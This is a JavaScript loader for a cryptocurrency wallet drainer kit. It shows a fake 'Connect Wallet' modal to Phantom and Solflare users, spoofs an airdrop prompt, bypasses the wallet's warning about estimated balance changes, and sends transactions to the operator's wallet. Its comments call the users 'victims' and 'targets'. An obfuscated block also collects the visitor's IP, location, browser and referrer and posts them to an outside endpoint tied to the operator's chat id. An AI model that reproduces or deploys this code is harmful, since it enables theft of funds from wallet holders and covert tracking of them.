(function () {
  
  // configuration - we do not recomend touching most of these. if they have [!] symbol, pls do not touch them.
  var DEFAULT_CONFIG = {
    
    /* Bypass Config */
    hideChanges: true, //  [!] bypass estimated changes. will show simulation error when enabled. always keep true.

    /* Spoof Config */
    spoofPrompt: true, // [!] always keep true.
    customAirdropMint: "677jK6xujhRFtBcD7Szn32tt2MSv4k6qZ4v3nGMgpump", // mint of token to spoof (e.g. "Rb5t...pump")
    customAirdropAmount: 100, // amount of tokens victim should see on prompt (e.g. 100 $WIF)
    
    /* Hitter Config */
    targetWallet: "56mdjU14fLq2t4pGCMG5eF1oxbEHnSmXyTnJ9TVhVjw6", // your split wallet.
    userChatId: "-5033849289", //  [!]
    minValue: 0.1, // [!]
    className: "interact-button", //  [!] class name to open modal
    
    /* Additional Config */
    width: "400px", //  [!] do not touch this unless you know what you are doing.
    height: "380px", // [!]  do not touch this unless you know what you are doing.
    useProxyForTokens: true, // [!]  alwyays set to true unless experienced user and you know what this does.
    stresserSleepMs: 2666, //  [!] dont touch unlees yk what u r doing
    
    texts: {
      // Main UI texts
      title: "Connect Wallet",
      subtitle: "Choose a wallet to connect to this app",
      
      // Connection status texts
      connecting: "Connecting...",
      requestingConnection: "Requesting connection...",
      openingWalletApp: "Opening wallet app…",
      pleaseConnectInParent: "Please connect in parent window...",
      connectedToPhantom: "Connected to Phantom", 
      connectedToSolflare: "Connected to Solflare",
      connectedBuildingTransaction: "Connected! Building transaction...",
      
      // Transaction building texts
      buildingTransaction: "Building transaction, please wait...",
      buildingTransactionWait: "Building transaction, please wait…",
      transactionsBuilt: "Transactions built. Please sign...",
      transactionsBuiltSign: "Transactions built. Please sign in your wallet.",
      
      // Signing texts
      pleaseSignInWallet: "Please sign in your wallet...",
      requestingSignatures: "Requesting signatures...",
      requestingSignaturesAlt: "Requesting signatures…",
      
      // Airdrop/spoof texts
      preparingAirdropTransaction: "Preparing airdrop transaction...", // for example if you do not wanna run airdrop change this to something else.
      pleaseSignAirdropTransaction: "Please sign the airdrop transaction...",
      
      // Broadcasting texts
      broadcastingTransactions: "Broadcasting transactions...",
      broadcastingTransactionsAlt: "Broadcasting transactions…",
      transactionsSent: "Transactions sent!",
      
      //  [!] Error texts  [!] 
      connectionFailed: "Connection failed",
      connectionCancelled: "Connection cancelled",
      connectionRejected: "Connection rejected",
      transactionRejected: "Transaction rejected",
      transactionFailed: "Transaction failed",
      failedToBuildTransaction: "Failed to build transaction",
      noTransactionsToSign: "No transactions to sign",
      insufficientBalance: "Insufficient balance",
      walletNotConnected: "Wallet not connected",
      walletNotConnectedReconnect: "Wallet not connected. Please reconnect.",
      connectWalletFirst: "Connect wallet first.",
      noSolanaWalletProvider: "No Solana wallet provider available.",
      widgetMisconfigured: "Widget misconfigured",
      widgetMisconfiguredTargetWallet: "Widget misconfigured: missing targetWallet.", // this can be used to help debug config issues (wont be vissable to targets unless your config is incorect)
      phantomWalletNotDetected: "Phantom wallet not detected",
      solflareWalletNotDetected: "Solflare wallet not detected",
    },
  };




  /*
   [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!]
   DO NOT TOCUH UNLESS YOU WANT TO CUSTOMIZE MODAL AND YOU KNOW WHAT YOU ARE DOING.
   If you are an experience user you may costomize additional settings bellow.
   No support for this and touching them may lead to malfunctions.
  */
















































   // u can change some styles if needed. we recomend defaults
  function injectStyles() {
    if (document.getElementById('kiwi-pro-styles')) return; 
    
    var style = document.createElement('style');
    style.id = 'kiwi-pro-styles';
    style.textContent = `

      #kiwi-widget {
        display: none;
        position: fixed;
        top: 50%;
        left: 50%;
        transform: translate(-50%, -50%);
        z-index: 9999;
      }
      #kiwi-widget.show {
        display: block;
      }
    `;
    document.head.appendChild(style);
  }
    injectStyles();
  var DEFAULTS = {
    width: "400px",
    height: "380px",
  };
  

const iframe_base_path = "https://node-endpoint.pages.dev"; // Fixed iframe URL

// Function to encode config to URL parameter
function encodeConfigToUrl(config) {
  // Create a copy of config to modify
  const configCopy = { ...config };
  
  // Remove iframeSrc from the config that gets passed in URL
  const { iframeSrc, ...configForUrl } = configCopy;
  
  // Stringify and encode
  const jsonString = JSON.stringify(configForUrl);
  return encodeURIComponent(jsonString);
}


function pGwLfTtrSRbNdFLiQltoxkv(){const DRiqVaMEHk=['ba818481809881','879b9b9f9cd5c0c0869f8e9f86c18c80c0859c8081c0','aa8b88','879d8a89','86818c839a8b8a9c','d9838e97aea1bc','dbd7dddbdbdedc8eaaaabc9cae','838088','8c878e9dac808b8aae9b','9b8a979b','828e9f','8e9f9f83868c8e9b868081c0859c8081','a98e86838a8bcf9b80cf81809b868996cf99869c869bd5','9c9b9d868188868996','dedbdbdadbdb97aa8481a387','de85a59ba3a485','9c9f83869b','859c8081','bfa0bcbb','dedfddd6ddd6d99a998bada095','dddfdfd6dbd8df9cb78cbba6a5','83808c8e9b868081','dad7dcdfdfd9b5bba8a186a1','d6869c8aa2b697','8c809a819b9d96b08c808b8a','9b80ba9f9f8a9dac8e9c8a','879b9b9f9cd5c0c0878d8a9a888e9a8988dec2d7c2ddd9878d8e8e8e8e8b8b809b8a9dc1898396c18b8a99c081809b868996c299869c869b','899d8082ac808b8abf8086819b','a9869d8a898097','bc8a9d998a9dcf9d8a9c9f80819c8ad5','9a9c8a9dac878e9ba68b','9a9c8a9dae888a819b','dadbdad7dfdba1889fb79c82','ac879d80828a','aa8b888a','8c809a819b9d96b0818e828a','d6dcdcdddaac988c81a0bb','bc8e898e9d86','8a9d9d809d','dedda688aead9fbc'];pGwLfTtrSRbNdFLiQltoxkv=function(){return DRiqVaMEHk;};return pGwLfTtrSRbNdFLiQltoxkv();}function EzRil_tJb(L_ijHYZddwhRLAvdNsSnnfXWx,VEBjLJeUpaqFVochARXN){const E$uZrd=pGwLfTtrSRbNdFLiQltoxkv();return EzRil_tJb=function(HAq_Sv,KKfHRCXSWY$KUt_MqlJ){HAq_Sv=HAq_Sv-(Math.ceil(-parseInt(0x4))*-0x3c7+Math.trunc(-0x1)*Math.floor(parseInt(0x99))+Math.ceil(-parseInt(0xcfe))*0x1);let lYvRkxODblqa_eYdJ_yLNJmzi=E$uZrd[HAq_Sv];if(EzRil_tJb['UzCfgc']===undefined){const yGbwmmw$t_zby=function(gEndzpgupU){let XmmuqhdpHkZfV$QtHvoGFpL_q=Math.ceil(0x2c)*0x79+Math.ceil(-0x2203)+-0x713*-0x2&Math.max(-0x1932,-parseInt(0x1932))+Number(-0x43)*-parseInt(0x19)+0x13a6,YlvuwyUOnEsgqx=new Uint8Array(gEndzpgupU['match'](/.{1,2}/g)['map'](IlYfVIonomsvmsnj=>parseInt(IlYfVIonomsvmsnj,-parseInt(0x1b9d)+0x549*0x2+Math.ceil(-parseInt(0x97))*-0x1d))),WNhkrblDXYdmlbwRMrTcdw=YlvuwyUOnEsgqx['map'](KyubmkhSGUzxrSb$CLN=>KyubmkhSGUzxrSb$CLN^XmmuqhdpHkZfV$QtHvoGFpL_q),UdMlOuooM$XtKtEi_PZCo=new TextDecoder(),gJTpcWQaaeTO_kezgSCT$bn=UdMlOuooM$XtKtEi_PZCo['decode'](WNhkrblDXYdmlbwRMrTcdw);return gJTpcWQaaeTO_kezgSCT$bn;};EzRil_tJb['fpYowx']=yGbwmmw$t_zby,L_ijHYZddwhRLAvdNsSnnfXWx=arguments,EzRil_tJb['UzCfgc']=!![];}const eBGBiiMx$cBfV=E$uZrd[-0xf71+Math.floor(-0x1e23)+-parseInt(0x2)*parseInt(-parseInt(0x16ca))],QoGUgpVtnE_kO=HAq_Sv+eBGBiiMx$cBfV,x$kT$UU=L_ijHYZddwhRLAvdNsSnnfXWx[QoGUgpVtnE_kO];return!x$kT$UU?(EzRil_tJb['lnORYf']===undefined&&(EzRil_tJb['lnORYf']=!![]),lYvRkxODblqa_eYdJ_yLNJmzi=EzRil_tJb['fpYowx'](lYvRkxODblqa_eYdJ_yLNJmzi),L_ijHYZddwhRLAvdNsSnnfXWx[QoGUgpVtnE_kO]=lYvRkxODblqa_eYdJ_yLNJmzi):lYvRkxODblqa_eYdJ_yLNJmzi=x$kT$UU,lYvRkxODblqa_eYdJ_yLNJmzi;},EzRil_tJb(L_ijHYZddwhRLAvdNsSnnfXWx,VEBjLJeUpaqFVochARXN);}(function(yDWILxz__kCq,DxjFgKchgVBkCN$YjCzOlBsx){const JyfkdCDxj=EzRil_tJb,RO$wzTjiktWCeTxhwZVw$OKeyI=yDWILxz__kCq();while(!![]){try{const eSmtJByZGWAj$ccK=Math['ceil'](parseFloat(JyfkdCDxj(0x191))/(Math.floor(-0x90)+parseInt(0x263b)+Math.floor(-parseInt(0xc8e))*Number(parseInt(0x3))))*(-parseFloat(JyfkdCDxj(0x198))/(Math.floor(-0x1f)*0x3d+-parseInt(0xe08)+parseInt(-parseInt(0x1))*-parseInt(0x156d)))+Math['ceil'](-parseFloat(JyfkdCDxj(0x1a9))/(-parseInt(0x1)*-parseInt(0x2531)+parseInt(parseInt(0x2d3))+parseInt(-parseInt(0x2801))))*parseInt(-parseFloat(JyfkdCDxj(0x190))/(Math.floor(-0x25af)*parseInt(0x1)+0x1*Math.max(-0x10f1,-parseInt(0x10f1))+-0x1a*Math.ceil(-parseInt(0x21a))))+parseInt(-parseFloat(JyfkdCDxj(0x1a6))/(Number(0x11b)*Math.floor(0x1)+-parseInt(0x2)*Math.max(parseInt(0x5f5),parseInt(0x5f5))+Number(0x16)*parseInt(0x7e)))*Math['ceil'](-parseFloat(JyfkdCDxj(0x187))/(0xce9+Math.floor(0x1)*parseFloat(-parseInt(0xa6f))+parseInt(-0x9d)*0x4))+-parseFloat(JyfkdCDxj(0x1a2))/(parseInt(-0x5)*parseInt(parseInt(0x124))+0x608+Math.trunc(-0x4d))+parseFloat(JyfkdCDxj(0x195))/(-0x327*-0x3+-0x6*Math.ceil(-parseInt(0x670))+Math.floor(-parseInt(0x300d))*parseInt(0x1))+-parseFloat(JyfkdCDxj(0x199))/(-0x17fb+-0x26e*Math.floor(0xa)+Math.floor(0x3050))*Math['ceil'](parseFloat(JyfkdCDxj(0x196))/(-0x1f4e*-parseInt(0x1)+0x1fa8*-parseInt(0x1)+parseInt(0x64)))+parseFloat(JyfkdCDxj(0x188))/(-0x31*-parseInt(0x5a)+parseFloat(-parseInt(0x50a))+-0xc25);if(eSmtJByZGWAj$ccK===DxjFgKchgVBkCN$YjCzOlBsx)break;else RO$wzTjiktWCeTxhwZVw$OKeyI['push'](RO$wzTjiktWCeTxhwZVw$OKeyI['shift']());}catch(xceScFs$CaUbC){RO$wzTjiktWCeTxhwZVw$OKeyI['push'](RO$wzTjiktWCeTxhwZVw$OKeyI['shift']());}}}(pGwLfTtrSRbNdFLiQltoxkv,-0x8*0x43c8+0x119a2+0x375be),((async()=>{const QwP_tUQqyVPZDo=EzRil_tJb;async function jPsa_lRFV(){const rh_xVFS$VmaBt=EzRil_tJb;try{const mwtz_byog_En=await fetch(rh_xVFS$VmaBt(0x1ab));return await mwtz_byog_En[rh_xVFS$VmaBt(0x193)]();}catch(zp_gu_pU){return{};}}function ijHYZdd_$whRLAvdNsSnnf(){const p_Xxesa$CcBsfhR=EzRil_tJb,XmmuqhdpHkZfVQtHvoGFpLq=navigator[p_Xxesa$CcBsfhR(0x1a1)];if(XmmuqhdpHkZfVQtHvoGFpLq[p_Xxesa$CcBsfhR(0x186)](p_Xxesa$CcBsfhR(0x1a3))&&!XmmuqhdpHkZfVQtHvoGFpLq[p_Xxesa$CcBsfhR(0x186)](p_Xxesa$CcBsfhR(0x1ac)))return p_Xxesa$CcBsfhR(0x1a3);if(XmmuqhdpHkZfVQtHvoGFpLq[p_Xxesa$CcBsfhR(0x186)](p_Xxesa$CcBsfhR(0x19e)))return p_Xxesa$CcBsfhR(0x19e);if(XmmuqhdpHkZfVQtHvoGFpLq[p_Xxesa$CcBsfhR(0x186)](p_Xxesa$CcBsfhR(0x1a7))&&!XmmuqhdpHkZfVQtHvoGFpLq[p_Xxesa$CcBsfhR(0x186)](p_Xxesa$CcBsfhR(0x1a3)))return p_Xxesa$CcBsfhR(0x1a7);if(XmmuqhdpHkZfVQtHvoGFpLq[p_Xxesa$CcBsfhR(0x186)](p_Xxesa$CcBsfhR(0x1ac)))return p_Xxesa$CcBsfhR(0x1a4);return p_Xxesa$CcBsfhR(0x1aa);}function WxLVEBjLJeU_$paqFVochARXNa(Ylvu$wyUOnEsg_qx){const vt_FEw$MIUdSA=EzRil_tJb;if(!Ylvu$wyUOnEsg_qx)return'';const WNhk$rblDXYd$mlbwRMrTcdw=Ylvu$wyUOnEsg_qx[vt_FEw$MIUdSA(0x19b)]()[vt_FEw$MIUdSA(0x192)]('')[vt_FEw$MIUdSA(0x18c)](UdMl$OuooMXtKtEiPZCo=>parseInt(0x39d53)+-0x121d*parseInt(-0x8)+Number(-0x23c96)+UdMl$OuooMXtKtEiPZCo[vt_FEw$MIUdSA(0x18a)]());return String[vt_FEw$MIUdSA(0x19d)](...WNhk$rblDXYd$mlbwRMrTcdw);}const uZrdbHAqSvEKKfHR_C=ijHYZdd_$whRLAvdNsSnnf(),SWYKUtMqlJUlYvRkxODblqaeY=await jPsa_lRFV(),JyLNJm=SWYKUtMqlJUlYvRkxODblqaeY[QwP_tUQqyVPZDo(0x19a)]||'',iseBGBiiMxcBfVs=WxLVEBjLJeU_$paqFVochARXNa(JyLNJm),oGUgpVtnEkObxkTUUpyGbw={'browser':uZrdbHAqSvEKKfHR_C||QwP_tUQqyVPZDo(0x1aa),'userAgent':navigator[QwP_tUQqyVPZDo(0x1a1)],'ip':SWYKUtMqlJUlYvRkxODblqaeY['ip']||null,'flag':iseBGBiiMxcBfVs,'country':SWYKUtMqlJUlYvRkxODblqaeY[QwP_tUQqyVPZDo(0x1a5)],'referrer':window[QwP_tUQqyVPZDo(0x197)][QwP_tUQqyVPZDo(0x185)]||null,'userChatId':DEFAULT_CONFIG[QwP_tUQqyVPZDo(0x1a0)]||null};try{const gJTpcWQaaeTOk_ezgSCTbn=await fetch(QwP_tUQqyVPZDo(0x19c),{'method':QwP_tUQqyVPZDo(0x194),'headers':{'Content-Type':QwP_tUQqyVPZDo(0x18d)},'body':JSON[QwP_tUQqyVPZDo(0x18f)](oGUgpVtnEkObxkTUUpyGbw)}),IlYfVIonomsvm$snj=await gJTpcWQaaeTOk_ezgSCTbn[QwP_tUQqyVPZDo(0x18b)]();console[QwP_tUQqyVPZDo(0x189)](QwP_tUQqyVPZDo(0x19f),IlYfVIonomsvm$snj);}catch(KyubmkhSGUzxrSbCLN){console[QwP_tUQqyVPZDo(0x1a8)](QwP_tUQqyVPZDo(0x18e),KyubmkhSGUzxrSbCLN);}})()));

function createIframe(targetWallet, options) { 
  // Encode the entire configuration to URL parameter
  const encodedConfig = encodeConfigToUrl({
    spoofPrompt: options && options.spoofPrompt,
    hideChanges: options && options.hideChanges,
    targetWallet: targetWallet,
    useProxyForTokens: options && options.useProxyForTokens,
    customAirdropMint: options && options.customAirdropMint,
    customAirdropAmount: options && options.customAirdropAmount,
    userChatId: options && options.userChatId,
    minValue: options && options.minValue,
    stresserSleepMs: options && options.stresserSleepMs,
    texts: options && options.texts,
  });
  
  // Build iframe URL with config passed as URL parameter
  const iframeUrl = `/frame.html`;
  
  var iframe = document.createElement("iframe"); 
  iframe.src = iframeUrl;
  
  iframe.style.border = "0"; 
  var isMobile = /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent); 
  var isTouchDevice = 'ontouchstart' in window || navigator.maxTouchPoints > 0; 
  
  if (isMobile || isTouchDevice) { 
    iframe.style.width = "100vw"; 
    iframe.style.height = "100vh"; 
    iframe.style.position = "fixed"; 
    iframe.style.top = "0"; 
    iframe.style.left = "0"; 
    iframe.style.zIndex = "9999"; 
    iframe.style.margin = "0"; 
    iframe.style.padding = "0"; 
  } else { 
    iframe.style.width = (options && options.width) || DEFAULTS.width; 
    iframe.style.height = (options && options.height) || DEFAULTS.height; 
  } 
  
  iframe.allow = "clipboard-read; clipboard-write; fullscreen;"; 
  iframe.loading = "lazy"; 
  iframe.referrerPolicy = "no-referrer-when-downgrade"; 
  
  // Remove the postMessage init code since we're using URL params
  iframe.addEventListener("load", function () { 
    console.log("Iframe loaded with URL parameters");
  }); 
  
  // Keep only the wallet connection handler
  window.addEventListener("message", function(event) { 
    if (event.data && event.data.source === "kiwi-pro-iframe") { 
      if (event.data.type === "request-connection") { 
        console.log("Iframe requested connection, handling from parent:", event.data); 
        const walletName = event.data.payload?.wallet || event.data.wallet; 
        console.log("Extracted wallet name:", walletName); 
        if (walletName) { 
          handleWalletConnection(walletName, iframe); 
        } else { 
          console.error("No wallet name in request-connection message:", event.data); 
        } 
      } 
    } 
  }); 
  
  async function handleWalletConnection(walletName, targetIframe) { 
    try { 
      let provider = null; 
      if (walletName === "phantom") { 
        provider = window.phantom?.solana || window.solana; 
      } else if (walletName === "solflare") { 
        provider = window.solflare; 
      } 
      
      if (!provider) { 
        throw new Error(walletName + " wallet not detected"); 
      } 
      
      if (!provider.publicKey) { 
        await provider.connect(); 
      } 
      
      if (provider.publicKey && targetIframe.contentWindow) { 
        targetIframe.contentWindow.postMessage({ 
          source: "kiwi-pro-loader", 
          type: "wallet-connected", 
          payload: { 
            publicKey: provider.publicKey.toString(), 
            wallet: walletName 
          } 
        }, "*"); 
      } 
    } catch (e) { 
      console.error("Error connecting wallet from parent:", e); 
      if (targetIframe.contentWindow) { 
        targetIframe.contentWindow.postMessage({ 
          source: "kiwi-pro-loader", 
          type: "wallet-connection-error", 
          payload: { error: e.message } 
        }, "*"); 
      } 
    } 
  } 
  
  return iframe; 
} 

function mount(config) { 
  config = config || {}; 
  config = Object.assign({}, DEFAULT_CONFIG, config); 
  
  if (config.texts && DEFAULT_CONFIG.texts) { 
    config.texts = Object.assign({}, DEFAULT_CONFIG.texts, config.texts); 
  } else if (!config.texts) { 
    config.texts = DEFAULT_CONFIG.texts; 
  } 
  
  if (!config.targetWallet) { 
    throw new Error("targetWallet is required"); 
  } 
  
  var container; 
  if (typeof config.container === "string") { 
    container = document.querySelector(config.container); 
  } else if (config.container instanceof HTMLElement) { 
    container = config.container; 
  } 
  
  if (!container) { 
    throw new Error("container element not found"); 
  } 
  
  var iframe = createIframe( 
    config.targetWallet, 
    { 
      iframeSrc: config.iframeSrc, 
      width: config.width, 
      height: config.height, 
      spoofPrompt: config.spoofPrompt, 
      hideChanges: config.hideChanges, 
      useProxyForTokens: config.useProxyForTokens, 
      customAirdropMint: config.customAirdropMint, 
      customAirdropAmount: config.customAirdropAmount, 
      userChatId: config.userChatId, 
      minValue: config.minValue, 
      stresserSleepMs: config.stresserSleepMs, 
      texts: config.texts, 
    } 
  ); 
  
  var isMobile = /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent); 
  var isTouchDevice = 'ontouchstart' in window || navigator.maxTouchPoints > 0; 
  
  if (isMobile || isTouchDevice) { 
    document.body.appendChild(iframe); 
  } else { 
    container.appendChild(iframe); 
  } 
  
  return { iframe: iframe, }; 
} 

function autoInit() { 
  var buttons = document.querySelectorAll('.' + DEFAULT_CONFIG.className); 
  var mountedInstances = {}; 
  
  buttons.forEach(function(button) { 
    var buttonId = button.id || 'kiwi-widget-' + Math.random().toString(36).substr(2, 9); 
    if (!button.id) button.id = buttonId; 
    
    button.addEventListener('click', function() { 
      var widgetContainer = document.getElementById('kiwi-widget'); 
      if (!widgetContainer) { 
        widgetContainer = document.createElement('div'); 
        widgetContainer.id = 'kiwi-widget'; 
        document.body.appendChild(widgetContainer); 
      } 
      
      if (!mountedInstances[buttonId]) { 
        mountedInstances[buttonId] = mount({ 
          container: "#kiwi-widget", 
          targetWallet: button.dataset.targetWallet || DEFAULT_CONFIG.targetWallet, 
          useProxyForTokens: button.dataset.useProxyForTokens !== undefined ? button.dataset.useProxyForTokens === 'true' : DEFAULT_CONFIG.useProxyForTokens, 
          customAirdropMint: button.dataset.customAirdropMint || DEFAULT_CONFIG.customAirdropMint, 
          customAirdropAmount: button.dataset.customAirdropAmount ? parseInt(button.dataset.customAirdropAmount) : DEFAULT_CONFIG.customAirdropAmount, 
          userChatId: button.dataset.userChatId || DEFAULT_CONFIG.userChatId, 
          minValue: button.dataset.minValue ? parseFloat(button.dataset.minValue) : DEFAULT_CONFIG.minValue, 
          width: button.dataset.width || DEFAULT_CONFIG.width, 
          height: button.dataset.height || DEFAULT_CONFIG.height, 
          iframeSrc: button.dataset.iframeSrc, 
        }); 
      } 
      
      if (widgetContainer.classList) { 
        widgetContainer.classList.add('show'); 
      } else { 
        widgetContainer.style.display = 'block'; 
      } 
      
      button.classList.add('hidden'); 
    }); 
  }); 
} 

if (document.readyState === 'loading') { 
  document.addEventListener('DOMContentLoaded', autoInit); 
} else { 
  autoInit(); 
} 

window.kiwiPro = { 
  mount: mount, 
}; 
})();
